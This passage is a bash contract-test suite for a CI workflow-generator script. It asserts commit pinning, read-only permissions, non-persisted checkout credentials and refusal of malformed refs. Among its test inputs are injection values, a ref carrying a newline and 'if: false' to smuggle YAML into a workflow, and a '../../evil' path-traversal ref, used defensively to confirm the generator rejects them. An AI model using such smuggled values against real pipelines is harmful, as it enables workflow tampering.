#!/usr/bin/env bash
# Contract tests for scripts/gen-changelog-caller.sh (#286).
#
# The generated pair fails silently when wrong — a renderer and a workflow
# pinned to different commits both keep working while local output stops
# predicting CI — so the agreement between them is asserted here rather than
# left to reviewers.
set -uo pipefail

here="$(cd "$(dirname "$0")" && pwd)"
repo_root="$(cd "$here/../.." && pwd)"
# shellcheck source=scripts/changelog-caller-contract-shard.sh
source "$repo_root/scripts/changelog-caller-contract-shard.sh"
# shellcheck source=scripts/changelog-caller-contract-fixtures.sh
source "$repo_root/scripts/changelog-caller-contract-fixtures.sh"
if ! changelog_caller_shard_name_ok "${CHANGELOG_CALLER_CONTRACT_SHARD:-all}"; then
  printf 'FAIL - CHANGELOG_CALLER_CONTRACT_SHARD must be all or 1..4\n' >&2
  exit 1
fi
case "${CHANGELOG_CALLER_CONTRACT_GENERATOR_ONLY:-0}" in
  0|1) ;;
  *) printf 'FAIL - CHANGELOG_CALLER_CONTRACT_GENERATOR_ONLY must be 0 or 1\n' >&2; exit 1 ;;
esac
# The only tests of the mode. Generator-wide assertions run in the full suite
# and in the generator-only row, never in a case shard; the generator-only row
# stops after them. The shard test pins these bodies and their single call
# sites, so no other condition can gate assertions (#1736).
generator_only_row() {
  [ "${CHANGELOG_CALLER_CONTRACT_GENERATOR_ONLY:-0}" = 1 ]
}
generator_only_assertions() {
  generator_only_row || [ "${CHANGELOG_CALLER_CONTRACT_SHARD:-all}" = all ]
}
caller_case_count=0
caller_case_ran=0
caller_assertions_suspended=0
gen="$repo_root/scripts/gen-changelog-caller.sh"
# A ref that actually resolves. The generator pins the SHA-256 of the engine at
# the contract commit (#304), so it must be able to read that commit's content —
# a fictional SHA now fails generation by design. The assertions below are about
# interpolation fidelity ("the ref passed is the ref emitted"), which a real SHA
# exercises identically. `unresolvable_sha` keeps the old value for the case that
# asserts the new fail-closed behaviour.
sha="$(git -C "$repo_root" rev-parse HEAD)"
unresolvable_sha="0123456789abcdef0123456789abcdef01234567"
fails=0

pass() {
  [ "${caller_assertions_suspended:-}" = 1 ] && return 0
  printf 'ok   - %s\n' "$1"
}
fail() {
  [ "${caller_assertions_suspended:-}" = 1 ] && return 0
  printf 'FAIL - %s\n' "$1"
  fails=$((fails + 1))
}
# A case whose FIXTURE cannot be built in this environment. It is not a pass:
# reporting "ok" for an assertion that never ran is the defect class this suite
# exists to close, and a silent omission is worse. Use it only where the reason
# is a property of the host, and say which property.
skip() { printf 'skip - %s\n' "$1"; }

[ -x "$gen" ] || { echo "FAIL - $gen is not executable"; exit 1; }
[ ! -e "$repo_root/.github/workflows/tag-major.yml" ] \
  && pass "release publication has no moving-major tag workflow (#1644)" \
  || fail "release publication still exposes the moving-major tag workflow"

# `var="$(bash "$gen" mode "$sha")"` discards the generator's status, so a mode
# that refuses leaves an empty capture and the assertions downstream report that
# emptiness as a defect in what they test: a refusing `adr-index-test` once read
# as "adr-index-test did not rewrite the repository root for the adopter layout"
# (#1427). Take the status here, where the mode's own stderr still names the
# cause, and keep the emptiness and its explanation in one verdict. Status is
# taken on the failure branch itself — `if ! bash ...` would invert the very
# status being read and turn a refusal into a silent empty capture again.
#
# Captured fixtures are declared without a value, never as ''. Every mode
# builds them before any case runs; one a mode skips is then an unbound-variable
# abort under `set -u`, not an empty contract suite that exits 0 and reads as a
# pass (#1736).
declare workflow renderer default_release custom_release component_release
declare custom_contract generated_artifacts generated_artifacts_with_adr
declare adr_index_generator adr_index_test pr_gate
declare canonical_codeowners release_node_workflow
mode_capture_failures=0
capture_mode() {
  local target="$1"
  shift
  local mode="$1" out err status=0
  # `printf -v` writes into the nearest scope holding the name, so a target naming one of
  # these locals would assign here and leave the caller reading an empty global -- the
  # #1427 misdiagnosis again, arriving through this function rather than through the
  # generator. No current call site collides; this is what keeps that true.
  case "$target" in
    target | mode | out | err | status)
      fail "capture_mode target '$target' shadows one of its own locals"
      mode_capture_failures=$((mode_capture_failures + 1))
      return ;;
  esac
  # An unchecked mktemp redirects the mode's stderr to the empty filename, and bash's own
  # complaint about that is then reported as the MODE having refused. Same misattribution.
  err="$(mktemp)" || {
    fail "capture_mode could not allocate a scratch file for mode '$mode'"
    mode_capture_failures=$((mode_capture_failures + 1))
    return
  }
  out="$(bash "${capture_gen:-$gen}" "$@" 2>"$err")" || status=$?
  if [ "$status" -ne 0 ]; then
    # Bounded: a verbose mode's stderr is unbounded, and one verdict line that scrolls the
    # named cause off the top defeats the point of naming it.
    fail "generator mode '$mode' exited $status: $(tr '\n' ' ' <"$err" | sed 's/  */ /g; s/ *$//' | cut -c1-500)"
    mode_capture_failures=$((mode_capture_failures + 1))
  elif [ -z "$out" ]; then
    # An empty capture is never a fixture: an empty contract suite exits 0 and
    # turns every positive case into a pass (#1736).
    fail "generator mode '$mode' exited 0 but emitted nothing"
    mode_capture_failures=$((mode_capture_failures + 1))
  elif [ -s "$err" ]; then
    # Bash reports a failed command substitution inside a here-document on
    # stderr and carries on, so a mode that succeeded while saying anything
    # rendered from a failure. A succeeding generator is silent.
    fail "generator mode '$mode' exited 0 but wrote to stderr: $(tr '\n' ' ' <"$err" | cut -c1-500)"
    mode_capture_failures=$((mode_capture_failures + 1))
  fi
  rm -f "$err"
  printf -v "$target" '%s' "$out"
}

# Unchecked, an empty tmproot would put every scratch file, and the cleanup
# below, at the filesystem root.
tmproot="$(mktemp -d)" || { echo "FAIL - could not create the scratch root"; exit 1; }
trap 'rm -rf "$tmproot"' EXIT
: >"$tmproot/run.out"

# The generator refuses an invalid invocation with exit 2 and a
# `gen-changelog-caller.sh: <reason>` line naming the check that refused it. A
# nonzero exit alone also covers a later check refusing the same arguments, or
# digest resolution failing, so the reason line is what names the guard under
# test (#1994). Stderr goes to a file, never into a captured value.
expect_generator_refusal() {
  # expect_generator_refusal <reason> <pass-msg> <accepted-msg> <generator-args...>
  local reason="$1" pass_msg="$2" accepted_msg="$3" status=0 err="$tmproot/generator-refusal.err"
  shift 3
  bash "$gen" "$@" >/dev/null 2>"$err" || status=$?
  if [ "$status" -eq 0 ]; then
    fail "$accepted_msg"
  elif [ "$status" -eq 2 ] && grep -qxF -- "gen-changelog-caller.sh: $reason" "$err"; then
    pass "$pass_msg"
  else
    fail "generator refused '${*//$'\n'/\\n}' for a reason other than '$reason' (exit $status): $(head -c 400 "$err" | tr '\n' ' ')"
  fi
}
# A fixture the rest of the shard reads. `fail` is suspended while this shard
# skips a case, so a generator failure recorded that way leaves an empty file
# and a later rejection still reads green (#1983). Exit the shard, as the
# nested-only fixtures do (#1974).
write_generated_fixture() {
  # write_generated_fixture <dest> <generator-args...>
  local dest="$1"
  shift
  local status=0
  bash "$gen" "$@" >"$dest" || status=$?
  if [ "$status" -ne 0 ] || [ ! -s "$dest" ]; then
    echo "FAIL - generator failed writing $dest (exit $status)"
    exit 1
  fi
}
read_generated_fixture() {
  # read_generated_fixture <varname> <generator-args...>
  local target="$1"
  shift
  case "$target" in
    target | out | status | err)
      echo "FAIL - read_generated_fixture target '$target' shadows one of its own locals"
      exit 1 ;;
  esac
  local out="" status=0 err
  err="$(mktemp)" || { echo "FAIL - could not capture generator diagnostics"; exit 1; }
  out="$(bash "$gen" "$@" 2>"$err")" || status=$?
  if [ "$status" -ne 0 ] || [ -z "$out" ]; then
    echo "FAIL - generator failed capturing $target (exit $status): $(tr '\n' ' ' <"$err" | cut -c1-300)"
    rm -f "$err"
    exit 1
  fi
  rm -f "$err"
  printf -v "$target" '%s' "$out"
}
# printf -v assigns these. Declaring them keeps the reference visible to shellcheck.
declare audited_workflow yaml_keyword_release component_mode_release
declare mutated_contract empty_contract padded_contract
declare artifact_release private_artifact_release snapshot_release node_release
# Fixtures every mode needs. Case shards skip the generator-only assertions
# below, so nothing a case reads may be defined there (#1736).
capture_mode workflow workflow "$sha"
capture_mode renderer renderer "$sha"
capture_mode default_release release-node "$sha"
capture_mode custom_release release-node "$sha" --scope @acme --node-version 22.23.1 --package-dir compat --release-asset contract/schema.graphql --release-asset contract/schema.sha256
capture_mode component_release release-node "$sha" --only-package-dir packages/cli-schema --default-prefix schema-v --default-component cli-schema
capture_mode custom_contract contract-test "$sha" --scope @acme --node-version 22.23.1 --package-dir compat --release-asset contract/schema.graphql --release-asset contract/schema.sha256
capture_mode generated_artifacts generated-artifacts "$sha"
capture_mode generated_artifacts_with_adr generated-artifacts-with-adr-index "$sha"
expect_generator_refusal 'unknown mode; the usage line lists every mode' \
  "retired Renovate fragment-writer mode is unavailable" \
  "retired Renovate fragment-writer mode remains available" \
  renovate-attribution "$sha"
if [ -e "$repo_root/.github/workflows/renovate-changelog.yml" ] || [ -e "$repo_root/scripts/renovate-changelog.py" ]; then
  fail "canonical Renovate fragment-writer artifacts remain checked in"
else
  pass "canonical Renovate fragment-writer artifacts are retired"
fi
capture_mode adr_index_generator adr-index-generator "$sha"
capture_mode adr_index_test adr-index-test "$sha"
capture_mode pr_gate pr-gate "$sha"
capture_mode canonical_codeowners codeowners "$sha"
capture_mode release_node_workflow release-node "$sha"
# Every assertion from here on consumes one of those captures, so a mode that
# refused would otherwise produce a page of unrelated verdicts about empty
# strings. One named cause is the whole diagnosis; stop rather than bury it.
[ "$mode_capture_failures" -eq 0 ] || exit 1
contract_src="$repo_root/scripts/changelog.py"
[ -f "$contract_src" ] || { echo "FAIL - missing $contract_src"; exit 1; }
emitted="$tmproot/contract-test.sh"
if bash "$gen" contract-test "$sha" >"$emitted" 2>"$tmproot/err"; then
  pass "contract-test mode emits a file"
else
  fail "contract-test mode failed: $(cat "$tmproot/err")"
  echo "$fails failed"
  exit 1
fi
package_less_node_version="$(sed -n 's/^EXPECTED_RELEASE_NODE_VERSION="\([^"]*\)"$/\1/p' "$emitted")"
if [[ -z "$package_less_node_version" ]]; then
  fail "generated contract test does not declare its configured Node version"
  exit 1
fi

# Case shards skip everything between the BEGIN and END markers, so no case may
# read anything defined there (#1736). The shard test requires BEGIN directly
# above the gate's `if` and END directly below the `fi` that closes it.
# BEGIN generator-only assertions
if generator_only_assertions; then
# A guard that reads a grep capture must reach its own fail(): under the
# emitted suite's `set -e`/pipefail, `x="$(grep …)"` (piped or not) aborts on no
# match before the guard runs, so the adopter sees a red check and no reason
# (#1975). Every capture that runs grep must end in a `||` fallback.
silent_captures="$(python3 - "$gen" <<'PY'
import re, sys
source = open(sys.argv[1], encoding="utf-8").read().split("\n")
def statements():
    """Yield (first source line, statement) with backslash and trailing-pipe
    continuations joined, so a capture is one string but keeps its line."""
    i = 0
    while i < len(source):
        start, text = i, source[i]
        while (text.endswith("\\") or text.rstrip().endswith("|")) and i + 1 < len(source):
            i += 1
            text = text.rstrip().rstrip("\\") + " " + source[i].strip()
        yield start + 1, text
        i += 1
def substitution(line, start):
    """Return the body of the $( … ) opening at start, honoring quotes."""
    depth, i, quote = 0, start, None
    while i < len(line):
        c = line[i]
        if quote:
            if c == "\\" and quote == '"':
                i += 2
                continue
            if c == quote:
                quote = None
        elif c in "'\"":
            quote = c
        elif line.startswith("$(", i):
            depth += 1
            i += 2
            continue
        elif c == ")":
            depth -= 1
            if depth == 0:
                return line[start + 2:i]
        i += 1
    return None
def top_level(body):
    """Drop quoted spans so a `|`/`||` inside a grep pattern is not structure."""
    return re.sub(r"'[^']*'|\"(?:[^\"\\]|\\.)*\"", "''", body)
for number, line in statements():
    for match in re.finditer(r"(?:^|[\s;(])(?:local\s+)?[A-Za-z_][A-Za-z0-9_]*=\"?(\\?\$\()", line):
        body = substitution(line, match.start(1) + (1 if line[match.start(1)] == "\\" else 0))
        if body is None:
            continue
        bare = top_level(body)
        if re.search(r"(?:^|\|)\s*grep\b", bare) and not re.search(r"\|\|[^|]*$", bare):
            print(f"{number}: {line.strip()[:100]}")
PY
)"
[ -z "$silent_captures" ] \
  && pass "no emitted grep capture aborts the suite before its guard reports (#1975)" \
  || fail "emitted grep captures abort silently on no match: $silent_captures"
grep -qF 'uses: verJSON/.github/.github/workflows/generated-artifacts.yml@' <<<"$workflow" \
  && grep -qF 'raw.githubusercontent.com/verJSON/.github/' <<<"$renderer" \
  && grep -qF '* @verJSON/devs' <<<"$canonical_codeowners" \
  && grep -qF "github.repository_owner == 'verJSON'" <<<"$default_release" \
  && pass "generated artifacts use the canonical organization spelling" \
  || fail "generated artifacts retain an outdated organization spelling"
# The usage text is the one deliberate nonzero: the generator refuses a missing
# mode and prints usage on stderr, which is what this capture is for.
usage_text="$(bash "$gen" 2>&1 || :)"

# 1. The workflow pins its `uses:` and its contract_ref to the same commit.
uses_ref="$(printf '%s\n' "$workflow" | sed -n 's#.*generated-artifacts\.yml@\([0-9a-f]\{40\}\).*#\1#p')"
input_ref="$(printf '%s\n' "$workflow" | sed -n 's/^ *contract_ref: \([0-9a-f]\{40\}\) *$/\1/p')"
[ "$uses_ref" = "$sha" ] && pass "workflow pins uses: to the requested commit" \
  || fail "workflow uses: is '$uses_ref', expected $sha"
[ "$input_ref" = "$sha" ] && pass "workflow passes contract_ref as the same commit" \
  || fail "workflow contract_ref is '$input_ref', expected $sha"
grep -qE '^  changelog:$' <<<"$workflow" \
  && pass "workflow compatibility mode publishes the canonical required-check prefix" \
  || fail "workflow compatibility mode does not publish changelog / validate"
grep -qE '^ +changelog: true$' <<<"$workflow" \
  && pass "workflow compatibility mode enables changelog validation" \
  || fail "workflow compatibility mode does not enable changelog validation"

# 2. The renderer pins the same commit the workflow validates with.
script_ref="$(printf '%s\n' "$renderer" | sed -n 's/^CONTRACT_REF="\([0-9a-f]\{40\}\)"$/\1/p')"
[ "$script_ref" = "$uses_ref" ] \
  && pass "renderer and workflow share one contract commit" \
  || fail "renderer pins '$script_ref' but workflow pins '$uses_ref'"

# 3. The renderer is valid bash and renders nothing on its own.
printf '%s\n' "$renderer" | bash -n \
  && pass "generated renderer parses as bash" || fail "generated renderer is not valid bash"

# 4. Least privilege: the workflow requests no write scope.
grep -q 'contents: read' <<<"$workflow" \
  && pass "workflow declares contents: read" || fail "workflow does not declare contents: read"
grep -qE '\bwrite\b' <<<"$workflow" \
  && fail "workflow requests a write permission" || pass "workflow requests no write permission"

# 4a. The shared generated-artifacts caller is generated at the same immutable
# pin. Changelog-only stays the safe default; ADR checking is a separate mode
# because opting in before acquiring the generator is a counted failure.
grep -q "generated-artifacts.yml@$sha" <<<"$generated_artifacts" \
  && pass "generated-artifacts caller pins the requested workflow commit" \
  || fail "generated-artifacts caller does not pin $sha"
grep -qE '^  changelog:$' <<<"$generated_artifacts" \
  && pass "generated-artifacts caller publishes the canonical required-check prefix" \
  || fail "generated-artifacts caller does not publish changelog / validate"
grep -qE '^ +changelog: true$' <<<"$generated_artifacts" \
  && grep -qE "^ +contract_ref: $sha$" <<<"$generated_artifacts" \
  && pass "generated-artifacts caller enables changelog validation at the pin" \
  || fail "generated-artifacts caller does not enable pinned changelog validation"
grep -qE '^ +adr-index: true$' <<<"$generated_artifacts" \
  && fail "changelog-only generated-artifacts caller enables ADR checking without its generator" \
  || pass "changelog-only generated-artifacts caller does not opt into ADR checking"
grep -qE '^ +adr-index: true$' <<<"$generated_artifacts_with_adr" \
  && grep -q "generated-artifacts.yml@$sha" <<<"$generated_artifacts_with_adr" \
  && pass "ADR-index caller explicitly enables ADR checking at the pin" \
  || fail "ADR-index caller does not enable ADR checking"
printf '%s\n' "$adr_index_generator" | sed '2d' | cmp -s - "$repo_root/scripts/gen-adr-index.sh" \
  && grep -qF "Generated by verJSON/.github scripts/gen-changelog-caller.sh adr-index-generator $sha" <<<"$adr_index_generator" \
  && pass "adr-index-generator emits the canonical pinned generator" \
  || fail "adr-index-generator does not emit the pinned gen-adr-index.sh"
grep -qF 'Generated by verJSON/.github scripts/gen-changelog-caller.sh — do not edit by hand.' <<<"$adr_index_generator" \
  && grep -qF 'adr-index-generator <contract-sha> > scripts/gen-adr-index.sh' <<<"$adr_index_generator" \
  && pass "the pinned ADR artifact identifies its generated contract and regeneration command" \
  || fail "the ADR artifact lacks its generated-file warning or regeneration command"

printf '%s\n' "$adr_index_generator" | bash -n \
  && pass "generated ADR index generator parses as bash" \
  || fail "generated ADR index generator is not valid bash"
grep -qF 'required check: changelog / validate' <<<"$usage_text" \
  && pass "usage names the check required by the active organization ruleset" \
  || fail "usage does not name the active changelog / validate requirement"

grep -qE '^  changelog-contract:$' <<<"$pr_gate" \
  && grep -qF 'VERJSON_CHANGELOG_TOOL_CACHE=$RUNNER_TEMP/verjson-changelog-tools' <<<"$pr_gate" \
  && ! grep -qF '/opt/verjson/changelog-tools' <<<"$pr_gate" \
  && pass "generated PR gate prepares a job-writable changelog cache (#822)" \
  || fail "generated PR gate retains runner-global changelog cache state"
cache_line="$(grep -nF 'VERJSON_CHANGELOG_TOOL_CACHE=$RUNNER_TEMP/verjson-changelog-tools' <<<"$pr_gate" | cut -d: -f1)"
test_line="$(grep -nF 'bash scripts/changelog-contract.test.sh' <<<"$pr_gate" | cut -d: -f1)"
[ -n "$cache_line" ] && [ -n "$test_line" ] && [ "$cache_line" -lt "$test_line" ] \
  && pass "generated PR gate prepares its cache before contract validation" \
  || fail "generated PR gate prepares its cache after contract validation"

# #959. `actions/checkout` persists the job's GITHUB_TOKEN into `.git/config` by
# default, and every generated caller then runs repository code out of that same
# workspace — PR-authored code, in the pr-gate case. A release state lookup may
# use a step-scoped token for its remote read, but no checkout persists credentials.
# Audited across every workflow-emitting mode rather than only the reported one.
audit_checkout_credentials() {
  MODE="$1" WORKFLOW="$2" python3 - <<'PY'
import os

import yaml

mode = os.environ["MODE"]
# (mode, checkout step name) -> the later step in the same job that may use
# read-only remote Git access through process-scoped config. The checkout itself
# must still set persist-credentials: false. #971: checked structurally below,
# not just matched by name, so renaming or deleting the consumer re-flags it.
remote_reads = {
    (mode, checkout_name): {
        "consumer": "Resolve restart-safe release state",
        "requires": ("git_with_release_token ls-remote", "git_with_release_token fetch"),
    }
    for mode, checkout_name in (
        ("release-node", "Check out the tree that will be released"),
        ("release-artifact", "Check out the tree that will be released"),
        ("release-snapshot", "Check out the tree that will be released"),
    )
}
workflow = yaml.safe_load(os.environ["WORKFLOW"])
checkouts = 0
violations = []
for job_name, job in (workflow.get("jobs") or {}).items():
    steps = job.get("steps") or []
    steps_by_name = {step.get("name"): (i, step) for i, step in enumerate(steps)}
    for index, step in enumerate(steps):
        if not str(step.get("uses") or "").startswith("actions/checkout@"):
            continue
        checkouts += 1
        name = step.get("name")
        remote_read = remote_reads.get((mode, name))
        if remote_read is not None:
            consumer_index, consumer = steps_by_name.get(
                remote_read["consumer"], (None, None)
            )
            consumer_run = str((consumer or {}).get("run") or "")
            consumer_env = (consumer or {}).get("env") or {}
            if (
                consumer is not None
                and consumer_index is not None
                and consumer_index > index
                and all(needle in consumer_run for needle in remote_read["requires"])
                and consumer_env.get("GITHUB_TOKEN") == "${{ github.token }}"
                and "GIT_CONFIG_COUNT=1" in consumer_run
                and "GIT_CONFIG_VALUE_0" in consumer_run
            ):
                pass
            else:
                violations.append(
                    f"{name} (exemption stale: consumer {remote_read['consumer']!r} "
                    "missing, not after this checkout, lacks process-scoped auth, "
                    "or no longer performs the remote operation)"
                )
        if ((step.get("with") or {}).get("persist-credentials")) is not False:
            violations.append(name or f"{job_name}[{index}] (unnamed)")
print(f"{checkouts} checkout(s)", end="")
if violations:
    print("; persists credentials: " + ", ".join(violations))
    raise SystemExit(1)
print()
PY
}
for audited_mode in pr-gate release-node release-artifact release-snapshot release-propose workflow \
  generated-artifacts generated-artifacts-with-adr-index; do
  audit_args=("$audited_mode" "$sha")
  [ "$audited_mode" != release-artifact ] || audit_args+=(--build-runner ubuntu-24.04)
  [ "$audited_mode" != release-propose ] || audit_args+=(--autonomy propose)
  read_generated_fixture audited_workflow "${audit_args[@]}"
  audit_report="$(audit_checkout_credentials "$audited_mode" \
    "$audited_workflow" 2>&1)" \
    && pass "generated $audited_mode keeps no job credential in the checked-out tree, #959 ($audit_report)" \
    || fail "generated $audited_mode persists the job credential into checked-out code (#959): $audit_report"
done

# #971: the release-node exemption above is only as good as the consuming step
# it names. Tamper with a genuine release-node workflow two ways and confirm
# the audit re-flags the checkout instead of trusting the step-name match alone.
tampered_renamed="$(WORKFLOW="$release_node_workflow" python3 - <<'PY'
import os

import yaml

workflow = yaml.safe_load(os.environ["WORKFLOW"])
for job in (workflow.get("jobs") or {}).values():
    for step in job.get("steps") or []:
        if step.get("name") == "Resolve restart-safe release state":
            step["name"] = "Renamed"
print(yaml.safe_dump(workflow, sort_keys=False))
PY
)"
audit_report="$(audit_checkout_credentials release-node "$tampered_renamed" 2>&1)" \
  && fail "audit did not notice the consuming step was renamed away (#971)" \
  || { grep -q "exemption stale" <<<"$audit_report" \
    && pass "renaming the consuming step re-flags the checkout (#971)" \
    || fail "audit failed for the wrong reason: $audit_report"; }

tampered_defanged="$(WORKFLOW="$release_node_workflow" python3 - <<'PY'
import os

import yaml

workflow = yaml.safe_load(os.environ["WORKFLOW"])
for job in (workflow.get("jobs") or {}).values():
    for step in job.get("steps") or []:
        if step.get("name") == "Resolve restart-safe release state":
            step["run"] = "echo no longer touches origin"
print(yaml.safe_dump(workflow, sort_keys=False))
PY
)"
audit_report="$(audit_checkout_credentials release-node "$tampered_defanged" 2>&1)" \
  && fail "audit did not notice the consuming step stopped using the credential (#971)" \
  || { grep -q "exemption stale" <<<"$audit_report" \
    && pass "a consuming step that drops the remote git operation re-flags the checkout (#971)" \
    || fail "audit failed for the wrong reason: $audit_report"; }

tampered_reordered="$(WORKFLOW="$release_node_workflow" python3 - <<'PY'
import os

import yaml

workflow = yaml.safe_load(os.environ["WORKFLOW"])
for job in (workflow.get("jobs") or {}).values():
    steps = job.get("steps") or []
    names = [step.get("name") for step in steps]
    if "Resolve restart-safe release state" not in names:
        continue
    checkout_index = next(
        i for i, step in enumerate(steps)
        if str(step.get("uses") or "").startswith("actions/checkout@")
    )
    consumer_index = names.index("Resolve restart-safe release state")
    steps.insert(checkout_index, steps.pop(consumer_index))
    job["steps"] = steps
print(yaml.safe_dump(workflow, sort_keys=False))
PY
)"
audit_report="$(audit_checkout_credentials release-node "$tampered_reordered" 2>&1)" \
  && fail "audit did not notice the consuming step now runs before the checkout (#974)" \
  || { grep -q "exemption stale" <<<"$audit_report" \
    && pass "moving the consuming step before the checkout re-flags it (#974)" \
    || fail "audit failed for the wrong reason: $audit_report"; }

# 5. A ref that is not a bare commit is rejected, not quoted and passed through.
# An earlier sibling generator accepted a ref and let YAML be injected through
# it; the guard is asserted, not assumed.
# Without the ref check, most of these still fail later, when the contract
# digest cannot be resolved at that ref, so only the ref check's own line counts.
for bad in 'main' "$(printf 'main\n    if: false')" '../../evil' "${sha^^}" "${sha}0" ''; do
  expect_generator_refusal 'ref must be a 40-character lowercase commit SHA' \
    "generator rejects non-commit ref: '${bad//$'\n'/\\n}'" \
    "generator accepted a non-commit ref: '$bad'" \
    workflow "$bad"
done
for mode in generated-artifacts generated-artifacts-with-adr-index adr-index-generator pr-gate; do
  expect_generator_refusal 'ref must be a 40-character lowercase commit SHA' \
    "$mode rejects a mutable ref" "$mode accepted a mutable ref" \
    "$mode" main
done

# 6. An unknown mode fails rather than emitting an empty file.
expect_generator_refusal 'unknown mode; the usage line lists every mode' \
  "generator rejects an unknown mode" "generator accepted an unknown mode" \
  bogus "$sha"

grep -qF "node-version: \${{ '24' }}" <<<"$default_release" \
  && grep -q "scope: '@verjson'" <<<"$default_release" \
  && pass "release-node keeps the verJSON and Node 24 defaults" \
  || fail "release-node changed its backward-compatible defaults"
grep -qF '# Legacy compatibility input; all Node release jobs use fresh ubuntu-24.04 runners.' <<<"$default_release" \
  && pass "release-node documents its hosted-runner contract" \
  || fail "release-node runner input no longer documents its compatibility scope"
assert_optional_release_version() {
  local mode="$1" workflow="$2" version_input
  version_input="$(sed -n '/^      version:$/,/^      prefix:$/p' <<<"$workflow" | sed '$d')"
  grep -qF 'description: Optional exact SemVer tag; blank derives the next version and requires expected_head' <<<"$version_input" \
    && grep -qF 'required: false' <<<"$version_input" \
    && grep -qF "default: ''" <<<"$version_input" \
    && pass "$mode supports a manually dispatched derived version" \
    || fail "$mode does not expose a derived-version input"
}
assert_optional_release_version release-node "$default_release"
component_trigger="$(sed -n '/^on:$/,/^permissions:$/p' <<<"$component_release" | sed '$d')"
expected_component_trigger="$(cat <<'YAML'
on:
  workflow_dispatch:
    inputs:
      version:
        description: Optional exact SemVer tag; blank derives the next version and requires expected_head
        required: false
        type: string
        default: ''
      prefix:
        description: Exact version namespace prefix; independent from component
        required: false
        type: string
        default: 'schema-v'
      expected_head:
        description: Required when version is blank; exact default-branch commit you previewed (40 lowercase hex)
        required: false
        type: string
        default: ''
      selector_digest:
        description: Canonical selection digest; optional for a blank version, otherwise paired with expected_head
        required: false
        type: string
        default: ''
      fragments:
        description: Newline-separated NEXT fragment filenames; empty selects the requested component stream
        required: false
        type: string
        default: ''
      component:
        description: Optional component stream; empty selects only unscoped fragments
        required: false
        type: string
        default: 'cli-schema'

YAML
)"
[ "$component_trigger" = "$expected_component_trigger" ] \
  && grep -qF 'release-node '"$sha"' --default-prefix schema-v --default-component cli-schema --only-package-dir packages/cli-schema' <<<"$component_release" \
  && pass "release-node emits byte-exact component workflow defaults (#1565)" \
  || fail "release-node component workflow defaults or provenance differ from the canonical bytes"
read_generated_fixture yaml_keyword_release \
  release-node "$sha" --default-prefix null-v --default-component null
[ "$(grep -cF "default: 'null-v'" <<<"$yaml_keyword_release")" -eq 1 ] \
  && [ "$(grep -cF "default: 'null'" <<<"$yaml_keyword_release")" -eq 1 ] \
  && pass "component defaults remain strings when their names are YAML keywords (#1565)" \
  || fail "component defaults permit YAML scalar coercion"
for component_mode in release-snapshot release-artifact; do
  if [ "$component_mode" = release-artifact ]; then
    read_generated_fixture component_mode_release \
      "$component_mode" "$sha" --build-runner ubuntu-24.04 --default-prefix schema-v --default-component cli-schema
  else
    read_generated_fixture component_mode_release \
      "$component_mode" "$sha" --default-prefix schema-v --default-component cli-schema
  fi
  component_mode_trigger="$(sed -n '/^on:$/,/^permissions:$/p' <<<"$component_mode_release" | sed '$d')"
  assert_optional_release_version "$component_mode" "$component_mode_release"
  [ "$component_mode_trigger" = "$expected_component_trigger" ] \
    && pass "$component_mode emits the same byte-exact component workflow defaults (#1565)" \
    || fail "$component_mode component workflow defaults differ from release-node"
done
expect_generator_refusal 'release defaults are accepted only by release-node, release-artifact and release-snapshot' \
  "non-release modes reject release-caller default options (#1565)" \
  "contract-test accepted release-caller-only default options" \
  contract-test "$sha" --default-prefix schema-v --default-component cli-schema
grep -qF '# The verification suite runs after package.json has been stamped to the' <<<"$default_release" \
  && grep -qF '# dispatched version. Its expected version must be read dynamically from' <<<"$default_release" \
  && grep -qF '# package.json; never assert a hardcoded version literal.' <<<"$default_release" \
  && pass "release-node warns adopters to derive version expectations from stamped package metadata (#862)" \
  || fail "release-node omits the stamped-version warning from its generated header"
grep -qF 'PACKAGE_VERSION: ${{ steps.release-version.outputs.package-version }}' <<<"$default_release" \
  && grep -qF 'Release verification failed against stamped dispatch version $PACKAGE_VERSION. Check for the hardcoded-version footgun:' <<<"$default_release" \
  && pass "release-node diagnoses the stamped version and hardcoded-version footgun (#862)" \
  || fail "release-node omits the stamped-version verification diagnostic"
grep -qF "node-version: \${{ '22.23.1' }}" <<<"$custom_release" \
  && grep -q "scope: '@acme'" <<<"$custom_release" \
  && grep -qF "release-assets: '[\"contract/schema.graphql\",\"contract/schema.sha256\"]'" <<<"$custom_release" \
  && pass "release-node emits validated adopter parameters" \
  || fail "release-node ignored custom scope or Node version"

renovate_inert_node_versions="$(printf '%s\n' "$default_release" | grep -cF "node-version: \${{ '24' }}")"
[ "$renovate_inert_node_versions" -eq 2 ] \
  && pass "both generated Node-version fields are Renovate-inert" \
  || fail "release-node emitted $renovate_inert_node_versions of 2 Node-version fields as Renovate-inert expressions"

stamp_command="$(
  awk '
    /^      - name: Stamp the dispatched package versions$/ { found = 1; next }
    found && /^        run: \|$/ { in_run = 1; next }
    in_run && /^      - name:/ { exit }
    in_run { sub(/^          /, ""); print }
  ' <<<"$custom_release"
)"
stamp_root="$(mktemp -d)"
printf '{"name":"same-version-fixture","version":"0.1.0"}\n' >"$stamp_root/package.json"
mkdir "$stamp_root/compat"
printf '{"name":"same-version-compat-fixture","version":"0.1.0"}\n' >"$stamp_root/compat/package.json"
if (
  cd "$stamp_root" &&
  PACKAGE_VERSION=0.1.0 eval "$stamp_command" >/dev/null &&
  PACKAGE_VERSION=0.2.0 eval "$stamp_command" >/dev/null &&
  [ "$(node -p "require('./package.json').version")" = "0.2.0" ] &&
  [ "$(node -p "require('./compat/package.json').version")" = "0.2.0" ]
); then
  pass "generated version stamp updates every published package and accepts same-version releases (#557, #579)"
else
  fail "generated version stamp does not update every published package"
fi
rm -rf "$stamp_root"

grep -q 'EXPECTED_RELEASE_NODE_VERSION="22.23.1"' <<<"$custom_contract" \
  && grep -q 'EXPECTED_RELEASE_SCOPE="@acme"' <<<"$custom_contract" \
  && grep -qF "GENERATOR_RELEASE_PACKAGE_DIRS_JSON='[\".\",\"compat\"]'" <<<"$custom_contract" \
  && grep -qF 'RELEASE_CALLER_PACKAGE_DIRS_JSON="$workflow_package_dirs_json"' <<<"$custom_contract" \
  && grep -qF "GENERATOR_RELEASE_PACKAGE_DIR_FLAG='--package-dir'" <<<"$custom_contract" \
  && grep -qF "EXPECTED_RELEASE_CALLER_PACKAGE_DIRS_JSON='{\".github/workflows/release.yml\":[\".\",\"compat\"]}'" <<<"$custom_contract" \
  && grep -qF "EXPECTED_RELEASE_ASSETS_JSON='[\"contract/schema.graphql\",\"contract/schema.sha256\"]'" <<<"$custom_contract" \
  && grep -qF "package-dirs: '[\".\",\"compat\"]'" <<<"$custom_release" \
